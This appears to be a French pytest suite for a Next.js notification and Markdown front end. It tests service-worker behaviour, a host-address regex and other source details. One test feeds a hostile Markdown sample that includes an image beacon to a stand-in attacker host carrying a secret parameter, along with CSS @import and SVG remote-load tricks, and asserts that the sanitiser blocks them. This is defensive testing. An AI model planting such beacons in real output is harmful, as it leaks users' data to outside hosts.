"""Interface (livekit_app) : service worker des notifications, rendu Markdown sans image distante,
balise viewport, police sous licence retirée. Les essais JavaScript passent par node ; sans node (ou
sans node_modules pour le rendu Markdown), ils sont sautés."""

import json
import re
import shutil
import subprocess
from pathlib import Path

import pytest

APP = Path(__file__).resolve().parent.parent / "livekit_app"
NODE = shutil.which("node")

# Service worker chargé dans un faux « self » : on capte les notifications montrées et on simule
# les réponses du backend aux boutons « Fait » / « Reporter 1 h ».
_SW_HARNESS = r"""
const fs = require('fs');
const vm = require('vm');
const [swPath, scenario] = process.argv.slice(2);
const handlers = {};
const shown = [];
let unsubscribed = false;
const self = {
  addEventListener: (name, fn) => { handlers[name] = fn; },
  skipWaiting: () => {},
  clients: { claim: async () => {}, matchAll: async () => [], openWindow: async () => {} },
  navigator: {},
  location: { origin: 'https://nova.example' },
  registration: {
    showNotification: async (title, options) => {
      if (options.renotify && !options.tag) throw new TypeError('renotify sans tag');
      shown.push({ title, ...options });
    },
    pushManager: {
      getSubscription: async () => ({ unsubscribe: async () => { unsubscribed = true; return true; } }),
    },
  },
};
const status = { ok: 200, unpaired: 401, down: 'network' }[scenario] ?? 200;
const fetch = async () => {
  if (status === 'network') throw new TypeError('Failed to fetch');
  return { ok: status < 400, status };
};
vm.runInNewContext(fs.readFileSync(swPath, 'utf8'), { self, fetch, console, URL, Number, JSON });
(async () => {
  const waits = [];
  const ev = (extra) => ({ waitUntil: (p) => waits.push(p), ...extra });
  if (scenario === 'push') {
    handlers.push(ev({ data: { json: () => ({ title: 'Résumé', body: 'b', tag: 'morning' }) } }));
    handlers.push(ev({ data: { json: () => ({ title: 'Sans tag', body: 'b' }) } }));
  } else {
    const notification = { body: 'Acheter du pain', tag: 'todo-1', data: { url: '/', todoId: 1 }, close: () => {} };
    handlers.notificationclick(ev({ action: 'todo-done', notification }));
  }
  await Promise.all(waits);
  console.log(JSON.stringify({ shown, unsubscribed }));
})();
"""


def _run_sw(tmp_path: Path, scenario: str) -> dict:
    harness = tmp_path / "harness.cjs"
    harness.write_text(_SW_HARNESS, encoding="utf-8")
    out = subprocess.run([NODE, str(harness), str(APP / "public" / "sw.js"), scenario],
                         capture_output=True, text=True, encoding="utf-8", timeout=30, check=True)
    return json.loads(out.stdout)


@pytest.mark.skipif(NODE is None, reason="node absent")
def test_sw_renotify_seulement_avec_etiquette(tmp_path: Path) -> None:
    shown = _run_sw(tmp_path, "push")["shown"]
    assert [n["title"] for n in shown] == ["Résumé", "Sans tag"]
    assert shown[0]["renotify"] is True and shown[0]["tag"] == "morning"
    assert not shown[1].get("renotify")


@pytest.mark.skipif(NODE is None, reason="node absent")
def test_sw_appareil_retire_message_juste(tmp_path: Path) -> None:
    res = _run_sw(tmp_path, "unpaired")
    assert res["unsubscribed"] is True
    body = res["shown"][0]["body"]
    assert "n'est plus appairé" in body and "injoignable" not in body


@pytest.mark.skipif(NODE is None, reason="node absent")
def test_sw_panne_reseau_reste_injoignable(tmp_path: Path) -> None:
    res = _run_sw(tmp_path, "down")
    assert res["unsubscribed"] is False
    assert "injoignable" in res["shown"][0]["body"]


@pytest.mark.skipif(NODE is None, reason="node absent")
def test_sw_fait_reussi_sans_notification(tmp_path: Path) -> None:
    assert _run_sw(tmp_path, "ok")["shown"] == []


_MD_HARNESS = r"""
import { createRequire } from 'module';
const [app, mod, md] = process.argv.slice(2);
const require = createRequire(app + '/package.json');
const React = require('react');
const { renderToStaticMarkup } = require('react-dom/server');
const sd = await import(app + '/node_modules/streamdown/dist/index.js');
const m = await import(mod);
const render = (plugins) => renderToStaticMarkup(React.createElement(sd.Block, {
  content: md, rehypePlugins: plugins, remarkPlugins: Object.values(sd.defaultRemarkPlugins) }));
console.log(JSON.stringify({ chat: render(m.chatRehypePlugins), ticket: render(m.ticketRehypePlugins) }));
"""


def _node_major() -> int:
    out = subprocess.run([NODE, "--version"], capture_output=True, text=True, check=True).stdout
    return int(out.strip().lstrip("v").split(".")[0])


@pytest.mark.skipif(NODE is None or not (APP / "node_modules" / "streamdown").is_dir(),
                    reason="node ou node_modules absent")
def test_markdown_sans_image_distante(tmp_path: Path) -> None:
    if _node_major() < 23:
        pytest.skip("node sans prise en charge du TypeScript")
    src = (APP / "components" / "studio" / "safeMarkdown.ts").read_text(encoding="utf-8")
    mod = tmp_path / "safeMarkdown.mts"
    mod.write_text(src.replace("from 'streamdown'", f"from '{APP}/node_modules/streamdown/dist/index.js'"),
                   encoding="utf-8")
    harness = tmp_path / "md.mjs"
    harness.write_text(_MD_HARNESS, encoding="utf-8")
    md = ("![x](https://attaquant.example/p.png?d=SECRET) "
          '<img src="https://b.example/i.png" srcset="https://c.example/s 1x"> '
          '<video poster="https://d.example/v.jpg"></video> '
          "![gh](https://private-user-images.githubusercontent.com/1/a.png) "
          "![d](data:image/png;base64,AAAA) [lien](https://ok.example) "
          "\n\n<style>@import url(https://e.example/x.css); body{background:url(https://e.example/s)}</style>\n\n"
          '<svg><filter id="f"><feImage href="https://f.example/i.png"/></filter></svg> '
          "[![badge](https://img.shields.io/x.svg)](https://destination.org)")
    out = subprocess.run([NODE, "--no-warnings", str(harness), str(APP), str(mod), md],
                         capture_output=True, text=True, encoding="utf-8", timeout=60, check=True)
    res = json.loads(out.stdout)
    for html in res.values():
        loaded = re.findall(r'(?:src|href|srcSet|imageSrcSet|poster)="([^"]+)"', html)
        imgs = re.findall(r'<img[^>]*src="([^"]+)"', html)
        # Aucune ressource de ces hôtes n'est chargée d'office : au mieux un lien à toucher.
        assert all(not u.startswith(("https://attaquant", "https://b.", "https://c.", "https://d."))
                   for u in imgs)
        assert not re.search(r"<link[^>]*attaquant", html)
        assert "Image externe (attaquant.example)" in html
        assert "c.example" not in html and "d.example" not in html
        assert "data:image/png;base64,AAAA" in imgs
        assert "https://ok.example/" in loaded
        # Feuille de style brute retirée avec son contenu, feImage retiré.
        assert "e.example" not in html and "<style" not in html
        assert "f.example" not in html
        # Badge dans un lien : pas de lien dans le lien, le lien garde sa cible.
        assert "[Image externe (img.shields.io) : badge]" in html
        assert not re.search(r'<a [^>]*>[^<]*<a ', html)
        assert 'href="https://img.shields.io' not in html
        assert "https://destination.org/" in loaded
    assert not any("githubusercontent" in u for u in re.findall(r'<img[^>]*src="([^"]+)"', res["chat"]))
    assert any("githubusercontent" in u for u in re.findall(r'<img[^>]*src="([^"]+)"', res["ticket"]))


def test_viewport_exporte_par_next() -> None:
    layout = (APP / "app" / "layout.tsx").read_text(encoding="utf-8")
    assert '<meta name="viewport"' not in layout
    assert re.search(r"export const viewport: Viewport = \{[^}]*viewportFit: 'cover'", layout)


def test_police_sous_licence_retiree() -> None:
    assert not (APP / "public" / "everett-light.woff").exists()


def test_adresse_du_pc_meme_regle_que_le_backend() -> None:
    """L'assistant n'accepte que ce que setup._HOST acceptera (IP ou nom, sans http:// ni port)."""
    from backend import setup

    src = (APP / "components" / "studio" / "Setup.tsx").read_text(encoding="utf-8")
    m = re.search(r"const deskOk =\s*!desktopOn \|\|\s*/(.+?)/\.test\(deskIp\.trim\(\)\)", src)
    assert m, "règle de l'adresse du PC introuvable dans Setup.tsx"
    ui = re.compile(m.group(1))
    assert ui.pattern == setup._HOST.pattern
    for value, ok in [("100.101.102.103", True), ("pc-gpu.tail1234.ts.net", True),
                      ("http://100.1.2.3", False), ("100.1.2.3:11434", False), ("", False)]:
        assert bool(ui.match(value)) is ok


def test_tableau_perime_signale_par_le_backend() -> None:
    """loadBoard lit les en-têtes X-Nova-Stale-* : le bandeau « GitHub indisponible » peut s'afficher."""
    src = (APP / "components" / "studio" / "work" / "api.ts").read_text(encoding="utf-8")
    back = (APP.parent / "backend" / "main.py").read_text(encoding="utf-8")
    lus = set(re.findall(r"r\.headers\.get\('(X-Nova-Stale-[A-Za-z-]+)'\)", src))
    envoyes = set(re.findall(r'response\.headers\["(X-Nova-Stale-[A-Za-z-]+)"\]', back))
    assert lus == envoyes == {"X-Nova-Stale-Error", "X-Nova-Stale-At"}


def test_plus_de_renvoi_au_point_d_acces_de_jetons() -> None:
    assert not (APP / "app" / "api" / "token" / "route.ts").exists()
    for name in ("README.md", ".env.example", "NOVA_NOTICE.md"):
        text = (APP / name).read_text(encoding="utf-8")
        assert "api/token" not in text and "nova-orb" not in text, name


def test_consigne_claude_linux_recharge_le_path() -> None:
    """Un nouveau terminal ne voit pas ~/.local/bin créé pendant l'installation : il faut ~/.profile."""
    src = (APP / "components" / "studio" / "Setup.tsx").read_text(encoding="utf-8")
    assert "reconnecte-toi (ou lance . ~/.profile dans le terminal), puis : npm install -g --prefix ~/.local" in src
    assert "ouvre un nouveau terminal, puis" not in src
    assert "docker-compose.yml" not in src  # sous Docker, claude est dans l'image : le conseil ne s'y affiche pas


def test_push_rattache_une_seule_fois() -> None:
    """refresh() ne renvoie l'abonnement qu'une fois par endpoint : un « push-off » n'est pas annulé à la
    réouverture du Studio, et l'ordre de « devices push » ne change pas à chaque ouverture."""
    src = (APP / "components" / "studio" / "work" / "push.ts").read_text(encoding="utf-8")
    assert "readFlag(ATTACHED_KEY) !== sub.endpoint" in src
    assert src.count("writeFlag(ATTACHED_KEY, sub.endpoint)") == 2  # après le renvoi réussi et après « Notifs »


def test_env_example_en_francais() -> None:
    text = (APP / ".env.example").read_text(encoding="utf-8")
    comments = [line for line in text.splitlines() if line.startswith("#") and "http" not in line]
    for mot in ("Otherwise", "Leave ", "Provide ", "from your"):
        assert not any(mot in line for line in comments), mot
